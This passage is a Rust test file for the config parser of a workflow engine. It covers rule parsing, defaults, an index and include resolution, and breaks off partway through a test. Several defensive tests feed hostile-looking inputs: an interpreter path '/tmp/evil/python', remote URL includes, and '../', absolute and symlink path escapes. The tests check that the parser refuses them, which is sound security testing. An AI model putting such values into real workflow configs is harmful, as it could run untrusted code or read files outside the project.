//! Verbatim test corpus relocated per issue #206.
#![allow(unused_imports)]
#![allow(deprecated)] // carried over from monolithic config.rs head

use super::*;
use crate::config::parse::resolve_rule_templates;
use std::collections::HashMap;

const MINIMAL_WORKFLOW: &str = r#"
    [workflow]
    name = "test-pipeline"
    version = "0.1.0"
"#;

const FULL_WORKFLOW: &str = r#"
    [workflow]
    name = "test-pipeline"
    version = "1.0.0"
    description = "A test pipeline"
    author = "Test"

    [config]
    reference = "/path/to/ref.fa"
    samples = "samples.csv"

    [defaults]
    threads = 4
    memory = "8G"

    [[rules]]
    name = "fastqc"
    input = ["{sample}_R1.fastq.gz"]
    output = ["qc/{sample}_fastqc.html"]
    threads = 2
    shell = "fastqc {input} -o qc/"

    [rules.environment]
    conda = "envs/qc.yaml"

    [[rules]]
    name = "align"
    input = ["{sample}_R1.fastq.gz"]
    output = ["{sample}.bam"]
    threads = 16
    memory = "32G"
    shell = "bwa mem {config.reference} {input} | samtools sort -o {output}"

    [rules.environment]
    docker = "biocontainers/bwa:0.7.17"
"#;

#[test]
fn parse_minimal_workflow() {
    let config = WorkflowConfig::parse(MINIMAL_WORKFLOW).unwrap();
    assert_eq!(config.workflow.name, "test-pipeline");
    assert_eq!(config.workflow.version, "0.1.0");
    assert!(config.rules.is_empty());
}

#[test]
fn rejected_interpreter_override_fails_config_validation() {
    // Issue #1013: a rejected interpreter override (security policy) must
    // fail parse-time validation, not warn-and-fall-back at run time.
    let toml = r#"
        [workflow]
        name = "interp-guard"

        [[rules]]
        name = "plot"
        output = ["plot.png"]
        script = "plot.py"
        interpreter = "/tmp/evil/python"
    "#;
    let err = WorkflowConfig::parse(toml)
        .map(|_| ())
        .expect_err("rejected interpreter must fail parse-time validation");
    let msg = err.to_string();
    assert!(
        msg.contains("not in safe directories") && msg.contains("rule 'plot'"),
        "error should carry the security reason and the rule, got: {msg}"
    );
}

#[test]
fn bare_interpreter_name_passes_config_validation() {
    let toml = r#"
        [workflow]
        name = "interp-ok"

        [[rules]]
        name = "plot"
        output = ["plot.png"]
        script = "plot.py"
        interpreter = "python3"
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    config.validate().expect("bare interpreter name is allowed");
}

#[test]
fn invalid_protected_output_pattern_fails_validation() {
    // H-4: a protection typo must be a hard error at load time — the old
    // matchers failed open and treated the path as unprotected.
    for bad in [
        "***",
        "results/a**b/x.bam",
        "results/[a-b",
        "ref/[/]",
        "ref/[a/b]",
        "ref/a[/b]",
    ] {
        let toml = format!(
            r#"
            [workflow]
            name = "protected-bad"

            [[rules]]
            name = "step"
            output = ["out.txt"]
            protected_output = ["{bad}"]
            shell = "touch out.txt"
            "#
        );
        let err = match WorkflowConfig::parse(&toml) {
            Err(err) => err,
            Ok(config) => config
                .validate()
                .expect_err("invalid protected pattern must fail validation"),
        };
        assert!(
            err.to_string().contains("protected_output"),
            "unexpected error for {bad}: {err}"
        );
    }
}

#[test]
fn valid_protected_output_patterns_pass_validation() {
    let toml = r#"
        [workflow]
        name = "protected-ok"

        [[rules]]
        name = "step"
        output = ["out.txt"]
        protected_output = [
            "results/*.bam",
            "results/{sample}.bam",
            "./results//*.secret",
            "results/./final.bam",
            "final.bam"
        ]
        shell = "touch out.txt"
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    config
        .validate()
        .expect("valid protected patterns are allowed");
}

#[test]
fn literal_empty_directory_input_path_fails_validation() {
    let toml = r#"
        [workflow]
        name = "empty-dir"

        [[rules]]
        name = "step"
        input = { path = "", pattern = "**/*.txt" }
        output = ["out.txt"]
        shell = "touch out.txt"
    "#;
    let err = match WorkflowConfig::parse(toml) {
        Err(err) => err,
        Ok(config) => config
            .validate()
            .expect_err("empty declared directory path must fail validation"),
    };
    assert!(
        err.to_string()
            .contains("directory input path cannot be empty"),
        "unexpected error: {err}"
    );
}

#[test]
fn parse_full_workflow() {
    let config = WorkflowConfig::parse(FULL_WORKFLOW).unwrap();
    assert_eq!(config.workflow.name, "test-pipeline");
    assert_eq!(config.rules.len(), 2);
    assert_eq!(config.rules[0].name, "fastqc");
    assert_eq!(config.rules[1].name, "align");
    assert_eq!(config.rules[0].environment.kind(), "conda");
    assert_eq!(config.rules[1].environment.kind(), "docker");
}

#[test]
fn config_values() {
    let config = WorkflowConfig::parse(FULL_WORKFLOW).unwrap();
    assert!(config.get_config_value("reference").is_some());
    assert!(config.get_config_value("nonexistent").is_none());
}

#[test]
fn duplicate_rule_names() {
    let toml_str = r#"
        [workflow]
        name = "test"

        [[rules]]
        name = "step1"
        output = ["out.txt"]
        shell = "echo hello"

        [[rules]]
        name = "step1"
        output = ["out2.txt"]
        shell = "echo world"
    "#;

    let result = WorkflowConfig::parse(toml_str);
    assert!(result.is_err());
    let err = result.unwrap_err().to_string();
    assert!(err.contains("duplicate rule name"));
}

#[test]
fn rule_names_list() {
    let config = WorkflowConfig::parse(FULL_WORKFLOW).unwrap();
    let names = config.rule_names();
    assert_eq!(names, vec!["fastqc", "align"]);
}

#[test]
fn get_rule_by_name() {
    let config = WorkflowConfig::parse(FULL_WORKFLOW).unwrap();
    assert!(config.get_rule("fastqc").is_some());
    assert!(config.get_rule("nonexistent").is_none());
}

// ---------------------------------------------------------------------------
// OPT-09 (issue #1520): O(1) rule-name index over `rules`
// ---------------------------------------------------------------------------

#[test]
fn rule_index_maintained_through_parse_and_expansion() {
    let toml = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]
        "#,
        r#"
        [[rules]]
        name = "assemble"
        input = ["raw/{sample}.fq"]
        output = ["contigs/{sample}/{assembler}/out.fa"]
        shell = "{assembler} {input[0]} -o {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();

    // After parse: one template rule, index matches the vector.
    assert_eq!(
        config.rule_index.len(),
        config.rules.len(),
        "parse must leave the OPT-09 index consistent"
    );
    assert!(config.rule_index.contains_key("assemble"));
    assert!(config.get_rule("assemble").is_some());

    // After fan-out: every expanded instance is reachable in O(1) and the
    // index grew with the vector (expand_wildcards reassigns `rules`).
    config.expand_wildcards().unwrap();
    assert_eq!(
        config.rule_index.len(),
        config.rules.len(),
        "expand_wildcards must rebuild the index"
    );
    assert_eq!(config.rules.len(), 2, "two value combos");
    for name in config.rules.iter().map(|r| r.name.clone()) {
        assert!(
            config.rule_index.contains_key(&name),
            "instance '{name}' missing from the index"
        );
        let rule = config
            .get_rule(&name)
            .unwrap_or_else(|| panic!("get_rule('{name}') must resolve after expansion"));
        assert_eq!(rule.name, name);
    }
    assert!(config.get_rule("assemble_absent").is_none());
}

#[test]
fn rule_index_after_output_pattern_consumer_pass() {
    let dir = tempfile::TempDir::new().unwrap();
    let workflow_path = dir.path().join("wf.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "fanout"

        [[rules]]
        name = "split"
        output_pattern = "results/chunks/{part}.txt"
        shell = "mkdir -p results/chunks && echo x > results/chunks/1.txt"

        [[rules]]
        name = "collect"
        input = ["results/chunks/{part}.txt"]
        output = ["results/merged/{part}.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    for part in ["1", "2"] {
        let path = dir.path().join(format!("results/chunks/{part}.txt"));
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, part).unwrap();
    }
    let split = config.get_rule("split").cloned().unwrap();
    let combos = config
        .discover_output_pattern_files(&split, dir.path())
        .unwrap();
    config.contribute_output_pattern_domain("split", combos);

    let new_names = config.expand_output_pattern_consumers().unwrap();
    assert_eq!(new_names, vec!["collect_1", "collect_2"]);
    // The instantiation pass pushed instances onto `rules` — the index must
    // have been rebuilt with them, not left to the linear-scan fallback.
    assert_eq!(
        config.rule_index.len(),
        config.rules.len(),
        "expand_output_pattern_consumers must rebuild the index"
    );
    assert!(config.rule_index.contains_key("collect_1"));
    assert!(config.get_rule("collect_1").is_some());
}

#[test]
fn rule_index_survives_pub_field_mutation_via_fallback() {
    // `rules` is `pub`: a mutation that bypasses `rebuild_rule_index` must
    // never change get_rule's ANSWER (it may only cost time — the len gate
    // and the per-hit name re-verification route to the historical scan).
    let mut config = WorkflowConfig::parse(FULL_WORKFLOW).unwrap();
    assert!(config.get_rule("fastqc").is_some());

    // Same-count replacement: index len still matches, so the fast path
    // probes, misses the renamed rule, and falls back to the scan.
    let renamed: Vec<Rule> = config
        .rules
        .iter()
        .map(|r| {
            let mut clone = r.clone();
            if clone.name == "fastqc" {
                clone.name = "renamed_qc".to_string();
            }
            clone
        })
        .collect();
    config.rules = renamed;
    assert!(config.get_rule("fastqc").is_none());
    assert!(config.get_rule("renamed_qc").is_some());

    // Different-count replacement: len gate routes straight to the scan.
    config.rules = vec![config.rules[0].clone()];
    assert_eq!(config.rules.len(), 1);
    let name = config.rules[0].name.clone();
    assert!(config.get_rule(&name).is_some());
    assert!(config.get_rule("fastqc").is_none());
}

#[test]
fn rule_index_first_occurrence_matches_the_scan() {
    // Duplicate names are rejected at DAG build, but a config can
    // transiently carry them between parse and the DAG; the index must
    // resolve exactly what `iter().find()` resolved — the FIRST match.
    let mut config = WorkflowConfig::parse(FULL_WORKFLOW).unwrap();
    let mut duplicate = config.rules[0].clone();
    duplicate.threads = Some(99);
    config.rules.push(duplicate);
    config.rebuild_rule_index();

    let found = config.get_rule(&config.rules[0].name).unwrap();
    assert_ne!(
        found.threads,
        Some(99),
        "the index must return the first occurrence, not the last"
    );
}

#[test]
fn rule_index_never_reaches_persisted_bytes() {
    // #[serde(skip)]: the derived map must be invisible to every
    // serialization of WorkflowConfig — the persisted/format bytes are
    // unchanged by OPT-09.
    let toml = values_workflow(
        r#"
        [[values]]
        name = "smp"
        values = ["a", "b"]
        "#,
        r#"
        [[rules]]
        name = "step"
        input = ["in_{smp}.txt"]
        output = ["out_{smp}.txt"]
        shell = "echo ok"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();
    assert!(
        !config.rule_index.is_empty(),
        "precondition: the index is populated"
    );

    let formatted = crate::format::format_workflow(&config);
    assert!(
        !formatted.contains("rule_index"),
        "the OPT-09 index must never be serialized"
    );

    // The skip is what keeps the bytes stable: emptying the map changes
    // nothing about the serialization.
    let mut stripped = config.clone();
    stripped.rule_index = HashMap::new();
    assert_eq!(
        formatted,
        crate::format::format_workflow(&stripped),
        "serialization must be identical with and without the index"
    );

    // Round-trip stability: reparse of the formatted text formats to the
    // same bytes (the deserialized config has an empty index and rebuilds
    // through parse, never through bytes).
    let reparsed = WorkflowConfig::parse(&formatted).unwrap();
    assert_eq!(
        formatted,
        crate::format::format_workflow(&reparsed),
        "parse → format must be a fixed point"
    );
    assert_eq!(
        reparsed.rule_index.len(),
        reparsed.rules.len(),
        "reparse rebuilds the index through parse"
    );
}

#[test]
fn apply_defaults_propagates() {
    let toml_str = r#"
        [workflow]
        name = "test"

        [defaults]
        threads = 8
        memory = "16G"

        [defaults.environment]
        conda = "envs/default.yaml"

        [[rules]]
        name = "step1"
        shell = "echo hello"

        [[rules]]
        name = "step2"
        threads = 2
        memory = "4G"
        shell = "echo world"

        [rules.environment]
        docker = "ubuntu:latest"
    "#;

    let mut config = WorkflowConfig::parse(toml_str).unwrap();
    config.apply_defaults();

    // step1 should get defaults
    let step1 = config.get_rule("step1").unwrap();
    assert_eq!(step1.threads, Some(8));
    assert_eq!(step1.memory.as_deref(), Some("16G"));
    assert_eq!(step1.environment.kind(), "conda");

    // step2 already has overrides, should keep them
    let step2 = config.get_rule("step2").unwrap();
    assert_eq!(step2.threads, Some(2));
    assert_eq!(step2.memory.as_deref(), Some("4G"));
    assert_eq!(step2.environment.kind(), "docker");
}

/// Issue #1210: `env_group` is documented as the highest-precedence
/// environment selector (workflow-format reference, "Named Environment
/// Groups": `env_group` → inline `[rules.environment]` → `[defaults]
/// environment`). `apply_defaults` used to fold only the defaults, so the
/// executor ran a conflicting inline spec while `env list` reported the
/// group's backend. The fold must materialize the documented precedence on
/// the path every execution surface reads.
#[test]
fn apply_defaults_folds_env_group_over_inline_environment() {
    let toml_str = r#"
        [workflow]
        name = "env-group-precedence"

        [defaults.environment]
        venv = "envs/default"

        [env_groups.group_env]
        docker = "biocontainers/bwa:0.7.17"

        [[rules]]
        name = "with_group"
        env_group = "group_env"
        shell = "echo grouped"

        [rules.environment]
        venv = "envs/inline"

        [[rules]]
        name = "inline_only"
        shell = "echo inline"

        [rules.environment]
        venv = "envs/inline"

        [[rules]]
        name = "defaulted"
        shell = "echo defaulted"

        [[rules]]
        name = "missing_group"
        env_group = "no_such_group"
        shell = "echo missing"

        [rules.environment]
        venv = "envs/inline"
    "#;

    let mut config = WorkflowConfig::parse(toml_str).unwrap();
    config.apply_defaults();

    let with_group = config.get_rule("with_group").unwrap();
    assert_eq!(
        with_group.environment.kind(),
        "docker",
        "env_group must override the conflicting inline environment on the run path"
    );
    assert_eq!(
        config.resolve_environment(with_group).unwrap(),
        with_group.environment,
        "env list/check (resolve_environment) and the folded run-path value must agree"
    );
    // Non-group rules keep the older, still-documented order.
    assert_eq!(
        config.get_rule("inline_only").unwrap().environment.kind(),
        "venv"
    );
    assert_eq!(
        config.get_rule("defaulted").unwrap().environment.kind(),
        "venv"
    );
    // The documented fallback for an undefined group: the inline spec is
    // used (validate reports E010 separately).
    assert_eq!(
        config.get_rule("missing_group").unwrap().environment.kind(),
        "venv"
    );
}

#[test]
fn apply_defaults_time_limit_flows_into_resources() {
    // defaults.time_limit fills every rule's resources.time_limit when the
    // rule doesn't declare one (catalog sweep 2026-08-29: eager/auto-sra
    // declared this key historically; the E017 whitelist used to reject it).
    let toml_str = r#"
        [workflow]
        name = "test"

        [defaults]
        time_limit = "48h"

        [[rules]]
        name = "step1"
        shell = "echo hello"

        [[rules]]
        name = "step2"
        shell = "echo world"

        [rules.resources]
        time_limit = "4h"
    "#;

    let mut config = WorkflowConfig::parse(toml_str).unwrap();
    config.apply_defaults();

    let step1 = config.get_rule("step1").unwrap();
    assert_eq!(step1.resources.time_limit.as_deref(), Some("48h"));
    let step2 = config.get_rule("step2").unwrap();
    assert_eq!(
        step2.resources.time_limit.as_deref(),
        Some("4h"),
        "rule-level resources.time_limit wins over the default"
    );
}

#[test]
fn apply_defaults_respects_resources_field() {
    // resources.threads / resources.memory (non-deprecated style) must
    // take precedence over [defaults]. A rule that declares only
    // resources.threads = 16 must not be overwritten by defaults.threads.
    let toml_str = r#"
        [workflow]
        name = "test"

        [defaults]
        threads = 8
        memory = "16G"

        [[rules]]
        name = "wide_rule"
        shell = "echo wide"

        [rules.resources]
        threads = 16
        memory = "32G"

        [[rules]]
        name = "inherit_rule"
        shell = "echo inherit"
    "#;

    let mut config = WorkflowConfig::parse(toml_str).unwrap();
    config.apply_defaults();

    // wide_rule declares resources.threads=16/resources.memory=32G —
    // defaults must NOT override these.
    let wide = config.get_rule("wide_rule").unwrap();
    assert_eq!(
        wide.effective_threads(),
        16,
        "resources.threads must win over defaults"
    );
    assert_eq!(
        wide.effective_memory(),
        Some("32G"),
        "resources.memory must win over defaults"
    );

    // inherit_rule has neither field — defaults apply.
    let inherit = config.get_rule("inherit_rule").unwrap();
    assert_eq!(inherit.effective_threads(), 8);
    assert_eq!(inherit.effective_memory(), Some("16G"));
}

#[test]
fn parse_include_directives() {
    let toml_str = r#"
        [workflow]
        name = "modular"

        [[include]]
        path = "common/qc.oxoflow"
        namespace = "qc"

        [[include]]
        path = "align.oxoflow"

        [[rules]]
        name = "step1"
        shell = "echo hello"
    "#;

    let config = WorkflowConfig::parse(toml_str).unwrap();
    assert_eq!(config.includes.len(), 2);
    assert_eq!(config.includes[0].path, "common/qc.oxoflow");
    assert_eq!(config.includes[0].namespace.as_deref(), Some("qc"));
    assert_eq!(config.includes[1].path, "align.oxoflow");
    assert!(config.includes[1].namespace.is_none());
}

#[test]
fn include_directive_deserialization() {
    let toml_str = r#"
        path = "sub/workflow.oxoflow"
        namespace = "sub"
    "#;

    let inc: IncludeDirective = toml::from_str(toml_str).unwrap();
    assert_eq!(inc.path, "sub/workflow.oxoflow");
    assert_eq!(inc.namespace.as_deref(), Some("sub"));
}

#[test]
fn workflow_with_advanced_rule_features() {
    let toml_str = r#"
        [workflow]
        name = "advanced"

        [[rules]]
        name = "scattered_call"
        input = ["{sample}.bam"]
        output = ["{sample}.vcf"]
        shell = "call {input} > {output}"
        when = "config.run_calling"
        retries = 2
        temp_output = ["{sample}.tmp"]
        protected_output = ["{sample}.vcf"]

        [rules.scatter]
        variable = "sample"
        values = ["S1", "S2"]
    "#;

    let config = WorkflowConfig::parse(toml_str).unwrap();
    let rule = &config.rules[0];
    assert_eq!(rule.when.as_deref(), Some("config.run_calling"));
    assert_eq!(rule.retries, 2);
    assert_eq!(rule.temp_output, vec!["{sample}.tmp"]);
    assert_eq!(rule.protected_output, vec!["{sample}.vcf"]);
    let scatter = rule.scatter.as_ref().unwrap();
    assert_eq!(scatter.variable, "sample");
    assert_eq!(scatter.values, vec!["S1", "S2"]);
}

#[test]
fn resolve_includes_with_namespace() {
    let dir = tempfile::tempdir().unwrap();

    let included_content = r#"
        [workflow]
        name = "included"

        [[rules]]
        name = "qc_step"
        shell = "fastqc"

        [[rules]]
        name = "trim_step"
        shell = "fastp"
    "#;
    let inc_path = dir.path().join("qc.oxoflow");
    std::fs::write(&inc_path, included_content).unwrap();

    let main_content = r#"
        [workflow]
        name = "main"

        [[include]]
        path = "qc.oxoflow"
        namespace = "qc"

        [[rules]]
        name = "align"
        shell = "bwa"
    "#;

    let mut config: WorkflowConfig = toml::from_str(main_content).unwrap();
    config.resolve_includes(dir.path()).unwrap();

    assert_eq!(config.rules.len(), 3);
    assert_eq!(config.rules[0].name, "align");
    assert_eq!(config.rules[1].name, "qc::qc_step");
    assert_eq!(config.rules[2].name, "qc::trim_step");
}

#[test]
fn resolve_includes_with_namespace_and_depends_on() {
    let dir = tempfile::tempdir().unwrap();

    // Included file has rules with internal dependencies
    let included_content = r#"
        [workflow]
        name = "included"

        [[rules]]
        name = "qc_step"
        shell = "fastqc"

        [[rules]]
        name = "trim_step"
        shell = "fastp"
        depends_on = ["qc_step"]
    "#;
    let inc_path = dir.path().join("qc.oxoflow");
    std::fs::write(&inc_path, included_content).unwrap();

    let main_content = r#"
        [workflow]
        name = "main"

        [[include]]
        path = "qc.oxoflow"
        namespace = "qc"

        [[rules]]
        name = "align"
        shell = "bwa"
    "#;

    let mut config: WorkflowConfig = toml::from_str(main_content).unwrap();
    config.resolve_includes(dir.path()).unwrap();

    assert_eq!(config.rules.len(), 3);
    // Find trim_step rule and check its depends_on
    let trim_rule = config
        .rules
        .iter()
        .find(|r| r.name == "qc::trim_step")
        .unwrap();
    assert_eq!(trim_rule.depends_on, vec!["qc::qc_step"]);
}

/// Issue #1152 (WF-01): a namespaced include must rewrite `extends` to the
/// module-qualified base name, exactly like `depends_on`. Before the fix the
/// load path merged `m::child_step` with `extends = "mid_step"`, and the
/// post-merge `resolve_rule_templates` could not find `mid_step` (it had been
/// renamed `m::mid_step`) — the whole workflow failed to load. Multi-level
/// (base -> mid -> child) also proves resolution runs after the merge on the
/// full `from_file` load path.
#[test]
fn resolve_includes_with_namespace_rewrites_extends() {
    let dir = tempfile::tempdir().unwrap();

    let included_content = r#"
        [workflow]
        name = "module"

        [[rules]]
        name = "base_step"
        threads = 4
        shell = "echo base"

        [[rules]]
        name = "mid_step"
        extends = "base_step"
        shell = "echo mid"

        [[rules]]
        name = "child_step"
        extends = "mid_step"
        shell = "echo child"
    "#;
    std::fs::write(dir.path().join("mod.oxoflow"), included_content).unwrap();

    let main_content = r#"
        [workflow]
        name = "main"

        [[include]]
        path = "mod.oxoflow"
        namespace = "m"

        [[rules]]
        name = "align"
        shell = "bwa"
    "#;
    let main_path = dir.path().join("main.oxoflow");
    std::fs::write(&main_path, main_content).unwrap();

    // Full load path: deserialize -> resolve_includes (namespace rewrite)
    // -> resolve_rule_templates.
    let config =
        WorkflowConfig::from_file(&main_path).expect("namespaced module with extends loads");

    assert_eq!(config.rules.len(), 4);
    let child = config
        .rules
        .iter()
        .find(|r| r.name == "m::child_step")
        .expect("m::child_step must be present");
    assert_eq!(child.extends.as_deref(), Some("m::mid_step"));
    // Inherited through m::mid_step — resolution used the resolved base, not
    // the pre-namespace snapshot.
    assert_eq!(child.threads, Some(4));
}

#[test]
fn resolve_includes_without_namespace() {
    let dir = tempfile::tempdir().unwrap();

    let included_content = r#"
        [workflow]
        name = "included"

        [[rules]]
        name = "helper"
        shell = "echo help"
    "#;
    let inc_path = dir.path().join("helper.oxoflow");
    std::fs::write(&inc_path, included_content).unwrap();

    let main_content = r#"
        [workflow]
        name = "main"

        [[include]]
        path = "helper.oxoflow"

        [[rules]]
        name = "main_step"
        shell = "echo main"
    "#;

    let mut config: WorkflowConfig = toml::from_str(main_content).unwrap();
    config.resolve_includes(dir.path()).unwrap();

    assert_eq!(config.rules.len(), 2);
    assert_eq!(config.rules[1].name, "helper");
}

#[test]
fn resolve_includes_with_namespace_external_depends_on() {
    let dir = tempfile::tempdir().unwrap();

    // Included file has rule that depends on external (main workflow) rule
    let included_content = r#"
        [workflow]
        name = "included"

        [[rules]]
        name = "post_process"
        shell = "samtools stats"
        depends_on = ["align"]  # External dependency - should NOT be prefixed
    "#;
    let inc_path = dir.path().join("post.oxoflow");
    std::fs::write(&inc_path, included_content).unwrap();

    let main_content = r#"
        [workflow]
        name = "main"

        [[include]]
        path = "post.oxoflow"
        namespace = "post"

        [[rules]]
        name = "align"
        shell = "bwa"
    "#;

    let mut config: WorkflowConfig = toml::from_str(main_content).unwrap();
    config.resolve_includes(dir.path()).unwrap();

    assert_eq!(config.rules.len(), 2);
    // Find post_process rule and check its depends_on is NOT prefixed
    let post_rule = config
        .rules
        .iter()
        .find(|r| r.name == "post::post_process")
        .unwrap();
    assert_eq!(post_rule.depends_on, vec!["align"]); // Not prefixed because "align" is external
}

#[test]
fn resolve_includes_skips_duplicate_rules() {
    let dir = tempfile::tempdir().unwrap();

    let included_content = r#"
        [workflow]
        name = "included"

        [[rules]]
        name = "shared_step"
        shell = "echo included"
    "#;
    let inc_path = dir.path().join("inc.oxoflow");
    std::fs::write(&inc_path, included_content).unwrap();

    let main_content = r#"
        [workflow]
        name = "main"

        [[include]]
        path = "inc.oxoflow"

        [[rules]]
        name = "shared_step"
        shell = "echo main"
    "#;

    let mut config: WorkflowConfig = toml::from_str(main_content).unwrap();
    config.resolve_includes(dir.path()).unwrap();

    // Should NOT add duplicate
    assert_eq!(config.rules.len(), 1);
    assert_eq!(config.rules[0].shell.as_deref(), Some("echo main"));
}

#[test]
fn resolve_includes_missing_file() {
    let dir = tempfile::tempdir().unwrap();

    let main_content = r#"
        [workflow]
        name = "main"

        [[include]]
        path = "nonexistent.oxoflow"
    "#;

    let mut config: WorkflowConfig = toml::from_str(main_content).unwrap();
    let result = config.resolve_includes(dir.path());
    assert!(result.is_err());
}

#[test]
fn resolve_includes_rejects_remote_urls_without_fetching() {
    let toml = r#"
        [workflow]
        name = "remote_include"
        version = "1.0.0"

        [[include]]
        path = "http://127.0.0.1:9/module.oxoflow"
    "#;
    let mut config = WorkflowConfig::parse(toml).expect("include directive parses");
    let dir = tempfile::tempdir().expect("tempdir");
    let err = config
        .resolve_includes(dir.path())
        .expect_err("remote URL includes must fail closed");
    let message = err.to_string();
    assert!(
        message.contains("remote URL includes are not supported"),
        "{message}"
    );
    assert!(message.contains("`repo`"), "{message}");
    assert!(message.contains("`ref`"), "{message}");
}

#[test]
fn validate_rejects_bad_execution_groups() {
    let toml_str = r#"
        [workflow]
        name = "test"

        [[execution_group]]
        name = "group1"
        rules = ["missing_rule"]

        [[rules]]
        name = "real_rule"
        shell = "echo hi"
    "#;

    let result = WorkflowConfig::parse(toml_str);
    assert!(result.is_err());
}

#[test]
#[allow(clippy::assertions_on_constants)]
fn resolve_includes_depth_limit() {
    let dir = tempfile::tempdir().unwrap();

    // A file that includes itself recurses forever unless the depth guard
    // stops it — each level re-reads the same content from disk.
    let circular = r#"
        [workflow]
        name = "circular"

        [[include]]
        path = "circular.oxoflow"
    "#;
    std::fs::write(dir.path().join("circular.oxoflow"), circular).unwrap();

    let mut config: WorkflowConfig = toml::from_str(circular).unwrap();
    let err = config
        .resolve_includes(dir.path())
        .expect_err("self-including workflow should hit the depth limit");

    let message = err.to_string();
    // The limit must stay high enough for legitimate nested includes —
    // the behavioral check above only proves the guard fires at *some*
    // depth, not that the depth is reasonable.
    assert!(
        MAX_INCLUDE_DEPTH >= 8,
        "include depth limit should be at least 8"
    );
    assert!(
        message.contains(&MAX_INCLUDE_DEPTH.to_string()),
        "error should name the depth limit, got: {message}"
    );
    assert!(
        message.contains("circular includes"),
        "error should point at circular includes, got: {message}"
    );
}

/// Issue #1285 (RB-04) case 1: an `http://` include must fail closed AND
/// make zero network connections. The refusal at parse.rs runs before any
/// dial, so a bound listener sees no accept. The listener is the falsifier:
/// if a future change were to fetch the URL, the accept count would rise.
#[test]
fn resolve_includes_remote_url_performs_zero_network_io() {
    use std::net::TcpListener;

    let listener = TcpListener::bind("127.0.0.1:0").expect("bind ephemeral listener");
    listener
        .set_nonblocking(true)
        .expect("listener must be non-blocking for the accept probe");
    let addr = listener.local_addr().expect("listener addr");

    let toml = format!(
        r#"
        [workflow]
        name = "remote_zero_io"

        [[include]]
        path = "http://{addr}/module.oxoflow"
    "#
    );
    let mut config: WorkflowConfig = toml::from_str(&toml).unwrap();
    let dir = tempfile::tempdir().expect("tempdir");
    let err = config
        .resolve_includes(dir.path())
        .expect_err("remote URL includes must fail closed");
    assert!(
        err.to_string()
            .contains("remote URL includes are not supported"),
        "{err}"
    );

    // Zero network I/O: nothing ever connected, so accept() is still empty.
    match listener.accept() {
        Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {}
        Ok(_) => panic!("remote include must not open a connection"),
        Err(e) => panic!("unexpected accept error: {e}"),
    }
}

/// Issue #1285 (RB-04) case 2: a repo include WITHOUT a pinned `ref` is
/// refused before any clone. No test covered this branch before.
#[test]
fn resolve_includes_repo_without_ref_is_refused() {
    let dir = tempfile::tempdir().unwrap();
    let content = r#"
        [workflow]
        name = "repo_without_ref"

        [[include]]
        path = "modules/qc.oxoflow"
        repo = "https://example.com/workflows.git"
    "#;
    let mut config: WorkflowConfig = toml::from_str(content).unwrap();
    let err = config
        .resolve_includes(dir.path())
        .expect_err("repo include without `ref` must fail closed");
    let message = err.to_string();
    assert!(message.contains("pin the module version"), "{message}");
    assert!(message.contains("without `ref`"), "{message}");
}

/// Issue #1285 (RB-04) case 4: a local include whose path aliases outside
/// the workflow directory (`..` or an absolute path) must be refused, never
/// silently read. Before the containment gate this resolved the sibling
/// file happily.
#[test]
fn resolve_includes_rejects_dotdot_path_escape() {
    let root = tempfile::tempdir().unwrap();
    let workdir = root.path().join("wf");
    std::fs::create_dir_all(&workdir).unwrap();
    // A real, readable module OUTSIDE the workflow directory.
    std::fs::write(
        root.path().join("outside.oxoflow"),
        "[workflow]\nname = \"outside\"\n",
    )
    .unwrap();

    let content = r#"
        [workflow]
        name = "escape"

        [[include]]
        path = "../outside.oxoflow"
    "#;
    let mut config: WorkflowConfig = toml::from_str(content).unwrap();
    let err = config
        .resolve_includes(&workdir)
        .expect_err("a `..` alias must not read outside the include base");
    assert!(
        err.to_string().contains("escapes the workflow directory"),
        "{err}"
    );
}

#[test]
fn resolve_includes_rejects_absolute_path_escape() {
    let root = tempfile::tempdir().unwrap();
    let workdir = root.path().join("wf");
    std::fs::create_dir_all(&workdir).unwrap();
    let outside = root.path().join("abs_outside.oxoflow");
    std::fs::write(&outside, "[workflow]\nname = \"abs\"\n").unwrap();

    let content = format!(
        r#"
        [workflow]
        name = "abs_escape"

        [[include]]
        path = "{}"
    "#,
        outside.display()
    );
    let mut config: WorkflowConfig = toml::from_str(&content).unwrap();
    let err = config
        .resolve_includes(&workdir)
        .expect_err("an absolute alias must not read outside the include base");
    assert!(
        err.to_string().contains("escapes the workflow directory"),
        "{err}"
    );
}

#[cfg(unix)]
#[test]
fn resolve_includes_rejects_symlink_escape() {
    let root = tempfile::tempdir().unwrap();
    let workdir = root.path().join("wf");
    std::fs::create_dir_all(&workdir).unwrap();
    let outside = root.path().join("link_target.oxoflow");
    std::fs::write(&outside, "[workflow]\nname = \"link\"\n").unwrap();
    // A symlink INSIDE the workflow dir pointing OUTSIDE it.
    std::os::unix::fs::symlink(&outside, workdir.join("linked.oxoflow")).unwrap();

    let content = r#"
        [workflow]
        name = "symlink_escape"

        [[include]]
        path = "linked.oxoflow"
    "#;
    let mut config: WorkflowConfig = toml::from_str(content).unwrap();
    let err = config
        .resolve_includes(&workdir)
        .expect_err("a symlink alias must not read outside the include base");
    assert!(
        err.to_string().contains("escapes the workflow directory"),
        "{err}"
    );
}

/// Issue #1285 review P2-a: containment is against the WORKFLOW ROOT, not
/// the including module's own directory. A module under a subdir including an
/// in-tree file via `../` must be ACCEPTED (a regression on the first cut of
/// the gate — legit nested `..` was refused), while one that escapes the
/// workflow root must still be REFUSED.
#[test]
fn resolve_includes_nested_in_tree_parent_accepted_but_escape_refused() {
    let workdir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(workdir.path().join("sub")).unwrap();
    // A real module at the workflow root.
    std::fs::write(
        workdir.path().join("legit.oxoflow"),
        r#"[workflow]
name = "legit"
version = "1.0.0"

[[rules]]
name = "legit_rule"
output = ["legit.txt"]
shell = "true"
"#,
    )
    .unwrap();
    // A module under `sub/` that includes the in-tree root module via `../`.
    // Target IS inside the workflow tree, so this must resolve.
